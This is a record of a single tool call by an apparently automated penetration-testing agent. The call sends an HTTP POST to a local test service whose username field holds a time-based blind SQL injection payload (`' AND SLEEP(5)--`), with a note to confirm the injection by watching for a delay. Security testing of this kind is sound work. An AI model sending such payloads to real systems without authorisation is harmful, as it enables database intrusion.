# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 关注响应延迟是否超过5秒确认时间盲注","directly_call_identifier":"sqli_time_based_sleep","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=test' AND SLEEP(5)--\u0026password=x","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32797/"}}
```

